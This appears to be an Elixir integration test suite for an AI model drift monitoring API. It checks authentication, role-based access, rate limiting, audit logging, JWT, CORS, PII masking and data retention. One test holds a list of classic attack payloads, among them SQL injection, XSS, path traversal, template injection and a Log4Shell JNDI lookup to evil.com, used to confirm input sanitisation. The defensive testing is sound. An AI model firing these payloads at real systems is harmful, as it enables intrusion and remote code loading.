defmodule AppAiDrift.Integration.SecurityTest do
  use AppAiDrift.DataCase, async: false

  import Plug.Conn
  import Plug.Test
  import Phoenix.ConnTest
  import ExUnit.CaptureLog

  alias AppAiDrift.{
    Core.EventIngestion,
    Auth.RBAC,
    Security.APIAuth,
    Storage.EventStore,
    Monitoring.AuditLogger
  }

  alias AiDriftWeb.Router

  @endpoint AiDriftWeb.Endpoint

  describe "Authentication & Authorization" do
    setup do
      # Start required services
      start_supervised!(EventStore)
      start_supervised!(AuditLogger)

      # Create test users and API keys
      {:ok, admin_key} = APIAuth.create_api_key("admin_key", :admin)
      {:ok, viewer_key} = APIAuth.create_api_key("viewer_key", :viewer)
      {:ok, operator_key} = APIAuth.create_api_key("operator_key", :operator)

      %{
        admin_key: admin_key,
        viewer_key: viewer_key,
        operator_key: operator_key
      }
    end

    test "rejects requests without API key" do
      event = %{
        "id" => "test-#{System.unique_integer()}",
        "timestamp" => DateTime.utc_now() |> DateTime.to_iso8601(),
        "model_name" => "test_model",
        "features" => %{"value" => 1.0},
        "prediction" => 0.5,
        "confidence" => 0.9
      }

      # Direct API call without authentication
      conn =
        build_test_conn()
        |> put_req_header("content-type", "application/json")
        |> post("/api/events", Jason.encode!(event))

      assert conn.status == 401
      assert conn.resp_body =~ "unauthorized"

      # Verify audit log captured unauthorized attempt
      logs =
        capture_log(fn ->
          AuditLogger.log_unauthorized_access("/api/events", nil)
        end)

      assert logs =~ "unauthorized_access"
    end

    test "rejects requests with invalid API key" do
      event = %{
        "id" => "test-#{System.unique_integer()}",
        "timestamp" => DateTime.utc_now() |> DateTime.to_iso8601(),
        "model_name" => "test_model",
        "features" => %{"value" => 1.0},
        "prediction" => 0.5,
        "confidence" => 0.9
      }

      conn =
        build_test_conn()
        |> put_req_header("content-type", "application/json")
        |> put_req_header("x-api-key", "***REMOVED***")
        |> post("/api/events", Jason.encode!(event))

      assert conn.status == 401
      assert conn.resp_body =~ "invalid"
    end

    test "viewer role cannot modify data" do
      # Viewers can read but not write
      conn =
        build_test_conn()
        |> put_req_header("x-api-key", "viewer_key")
        |> get("/api/events?model_name=test_model")

      # Can read
      assert conn.status == 200

      # Try to create event as viewer
      event = %{
        "id" => "test-#{System.unique_integer()}",
        "timestamp" => DateTime.utc_now() |> DateTime.to_iso8601(),
        "model_name" => "test_model",
        "features" => %{"value" => 1.0},
        "prediction" => 0.5,
        "confidence" => 0.9
      }

      conn =
        build_test_conn()
        |> put_req_header("content-type", "application/json")
        |> put_req_header("x-api-key", "viewer_key")
        |> post("/api/events", Jason.encode!(event))

      # Forbidden
      assert conn.status == 403
      assert conn.resp_body =~ "insufficient permissions"

      # Try to delete as viewer
      conn =
        build_test_conn()
        |> put_req_header("x-api-key", "viewer_key")
        |> delete("/api/events/some_id")

      assert conn.status == 403
    end

    test "operator role has limited admin access" do
      # Operators can read and write events
      event = %{
        "id" => "test-#{System.unique_integer()}",
        "timestamp" => DateTime.utc_now() |> DateTime.to_iso8601(),
        "model_name" => "test_model",
        "features" => %{"value" => 1.0},
        "prediction" => 0.5,
        "confidence" => 0.9
      }

      conn =
        build_test_conn()
        |> put_req_header("content-type", "application/json")
        |> put_req_header("x-api-key", "operator_key")
        |> post("/api/events", Jason.encode!(event))

      # Can create
      assert conn.status == 201

      # But cannot manage API keys
      conn =
        build_test_conn()
        |> put_req_header("content-type", "application/json")
        |> put_req_header("x-api-key", "operator_key")
        |> post("/api/admin/api-keys", Jason.encode!(%{name: "new_key", role: "viewer"}))

      # Cannot manage API keys
      assert conn.status == 403
    end

    test "admin role has full access" do
      # Admins can do everything
      event = %{
        "id" => "test-#{System.unique_integer()}",
        "timestamp" => DateTime.utc_now() |> DateTime.to_iso8601(),
        "model_name" => "test_model",
        "features" => %{"value" => 1.0},
        "prediction" => 0.5,
        "confidence" => 0.9
      }

      # Create event
      conn =
        build_test_conn()
        |> put_req_header("content-type", "application/json")
        |> put_req_header("x-api-key", "admin_key")
        |> post("/api/events", Jason.encode!(event))

      assert conn.status == 201

      # Manage API keys
      conn =
        build_test_conn()
        |> put_req_header("content-type", "application/json")
        |> put_req_header("x-api-key", "admin_key")
        |> post("/api/admin/api-keys", Jason.encode!(%{name: "new_key", role: "viewer"}))

      assert conn.status in [200, 201]

      # Access admin endpoints
      conn =
        build_test_conn()
        |> put_req_header("x-api-key", "admin_key")
        |> get("/api/admin/audit-logs")

      assert conn.status == 200
    end

    test "rate limiting prevents API abuse" do
      # Test rate limiting (assuming 100 requests per minute)
      api_key = "test_rate_limit_key"
      {:ok, _} = APIAuth.create_api_key(api_key, :operator)

      # Send many requests rapidly
      results =
        Enum.map(1..150, fn i ->
          event = %{
            "id" => "rate-test-#{i}",
            "timestamp" => DateTime.utc_now() |> DateTime.to_iso8601(),
            "model_name" => "test_model",
            "features" => %{"value" => Float.round(:rand.uniform(), 2)},
            "prediction" => :rand.uniform(),
            "confidence" => :rand.uniform()
          }

          conn =
            build_test_conn()
            |> put_req_header("content-type", "application/json")
            |> put_req_header("x-api-key", api_key)
            |> post("/api/events", Jason.encode!(event))

          conn.status
        end)

      # Count successful vs rate limited
      successful = Enum.count(results, &(&1 in [200, 201]))
      rate_limited = Enum.count(results, &(&1 == 429))

      IO.puts("\nRate Limiting Test Results:")
      IO.puts("  Successful: #{successful}")
      IO.puts("  Rate Limited: #{rate_limited}")

      # Should enforce rate limit
      assert rate_limited > 0
      # Should not exceed rate limit
      assert successful <= 100
    end

    test "audit trail captures all security events" do
      _logs =
        capture_log(fn ->
          # Failed authentication
          _conn =
            build_test_conn()
            |> put_req_header("content-type", "application/json")
            |> post("/api/events", Jason.encode!(%{}))

          # Failed authorization
          _conn =
            build_test_conn()
            |> put_req_header("x-api-key", "viewer_key")
            |> delete("/api/events/123")

          # Successful admin action
          _conn =
            build_test_conn()
            |> put_req_header("x-api-key", "admin_key")
            |> get("/api/admin/audit-logs")
        end)

      # Check audit entries
      audit_entries = AuditLogger.get_recent_entries(10)

      # Should have entries for security events
      assert Enum.any?(audit_entries, fn entry ->
               entry.action in ["unauthorized_access", "permission_denied", "admin_access"]
             end)
    end

    test "prevents SQL injection attacks" do
      # Test that user input is properly sanitized
      malicious_inputs = [
        "'; DROP TABLE events; --",
        "1' OR '1'='1",
        "<script>alert('XSS')</script>",
        "../../etc/passwd",
        "%00",
        # Template injection
        "{{7*7}}",
        # Log4Shell pattern
        "${jndi:ldap://evil.com/a}"
      ]

      Enum.each(malicious_inputs, fn input ->
        event = %{
          "id" => input,
          "timestamp" => DateTime.utc_now() |> DateTime.to_iso8601(),
          "model_name" => input,
          "features" => %{"malicious" => input},
          "prediction" => 0.5,
          "confidence" => 0.9,
          "metadata" => %{"injection" => input}
        }

        # Attempt to ingest with malicious data
        result = EventIngestion.ingest(event)

        # Should either sanitize or reject, never execute
        case result do
          {:ok, sanitized_event} ->
            # If accepted, must be sanitized
            refute sanitized_event.id == input
            refute String.contains?(inspect(sanitized_event), "DROP TABLE")
            refute String.contains?(inspect(sanitized_event), "<script>")

          {:error, _reason} ->
            # Rejected malicious input - this is fine
            assert true
        end
      end)

      # Verify database is intact
      assert {:ok, _} = EventStore.get_recent_events("test_model", 1)
    end

    test "JWT token validation and refresh" do
      # If using JWT tokens alongside API keys
      {:ok, token} = APIAuth.generate_jwt("test_user", :operator)

      # Valid token should work
      conn =
        build_test_conn()
        |> put_req_header("authorization", "Bearer #{token}")
        |> get("/api/events")

      assert conn.status == 200

      # Expired token should be rejected
      expired_token = generate_expired_jwt()

      conn =
        build_test_conn()
        |> put_req_header("authorization", "Bearer #{expired_token}")
        |> get("/api/events")

      assert conn.status == 401
      assert conn.resp_body =~ "expired"

      # Malformed token should be rejected
      conn =
        build_test_conn()
        |> put_req_header("authorization", "Bearer malformed.token.here")
        |> get("/api/events")

      assert conn.status == 401
    end

    test "CORS headers properly configured" do
      # Test CORS for API endpoints
      conn =
        build_test_conn()
        |> put_req_header("origin", "https://trusted-domain.com")
        |> put_req_header("x-api-key", "viewer_key")
        |> options("/api/events")

      assert get_resp_header(conn, "access-control-allow-origin") != []
      assert get_resp_header(conn, "access-control-allow-methods") != []
      assert get_resp_header(conn, "access-control-allow-headers") != []

      # Untrusted origin should be rejected or restricted
      conn =
        build_test_conn()
        |> put_req_header("origin", "https://evil-site.com")
        |> put_req_header("x-api-key", "viewer_key")
        |> options("/api/events")

      allowed_origin = get_resp_header(conn, "access-control-allow-origin")
      refute allowed_origin == ["https://evil-site.com"]
    end

    test "session fixation prevention" do
      # Ensure sessions are properly regenerated after privilege escalation
      # This test assumes session-based auth is also available

      # Initial low-privilege session
      conn =
        build_test_conn()
        |> init_session_for_test(%{})
        |> fetch_session()
        |> put_session(:user_role, :viewer)
        |> put_session(:session_id, "initial_session_123")

      initial_session_id = get_session(conn, :session_id)

      # Escalate privileges (e.g., login as admin)
      conn =
        conn
        |> put_session(:user_role, :admin)
        # Force new session
        |> configure_session(renew: true)

      # Session ID should change after privilege escalation
      new_session_id = get_session(conn, :session_id)
      assert initial_session_id != new_session_id
    end
  end

  describe "Data Privacy & Compliance" do
    test "PII data is properly masked in logs" do
      event_with_pii = %{
        "id" => "pii-test-#{System.unique_integer()}",
        "timestamp" => DateTime.utc_now() |> DateTime.to_iso8601(),
        "model_name" => "test_model",
        "features" => %{
          "email" => "user@example.com",
          "ssn" => "123-45-6789",
          "credit_card" => "4111-1111-1111-1111"
        },
        "prediction" => 0.5,
        "confidence" => 0.9
      }

      logs =
        capture_log(fn ->
          EventIngestion.ingest(event_with_pii)
        end)

      # PII should be masked in logs
      refute logs =~ "user@example.com"
      refute logs =~ "123-45-6789"
      refute logs =~ "4111-1111-1111-1111"

      # Should show masked versions instead
      assert logs =~ "***" or logs =~ "[REDACTED]" or logs =~ "[MASKED]"
    end

    test "data retention policies are enforced" do
      # Create old events that should be purged
      old_timestamp = DateTime.utc_now() |> DateTime.add(-31, :day)

      old_events =
        Enum.map(1..10, fn i ->
          %{
            "id" => "old-#{i}",
            "timestamp" => DateTime.to_iso8601(old_timestamp),
            "model_name" => "retention_test",
            "features" => %{"value" => i},
            "prediction" => 0.5,
            "confidence" => 0.9
          }
        end)

      Enum.each(old_events, &EventIngestion.ingest/1)

      # Run data retention job
      {:ok, purged_count} = AppAiDrift.Jobs.DataRetention.perform(%{})

      # Old events should be purged
      assert purged_count > 0

      # Verify old events are gone
      old_events_remaining =
        EventStore.get_events_before(DateTime.utc_now() |> DateTime.add(-30, :day))

      assert length(old_events_remaining) == 0
    end
  end

  # Helper functions
  defp generate_expired_jwt do
    # Generate a JWT that's already expired
    # This is a mock - implement based on your JWT library
    "***REMOVED***.eyJleHAiOjE2MDk0NTkyMDB9.expired"
  end

  defp build_test_conn do
    # Build a test connection
    conn(:get, "/")
  end

  defp init_session_for_test(conn, session_data) do
    # Initialize test session
    conn
    |> Map.put(:secret_key_base, "test_secret_key_base_for_testing_only")
    |> Plug.Session.call(
      Plug.Session.init(
        store: :cookie,
        key: "_test_key",
        signing_salt: "test_salt"
      )
    )
    |> fetch_session()
    |> Map.put(:session, session_data)
  end
end
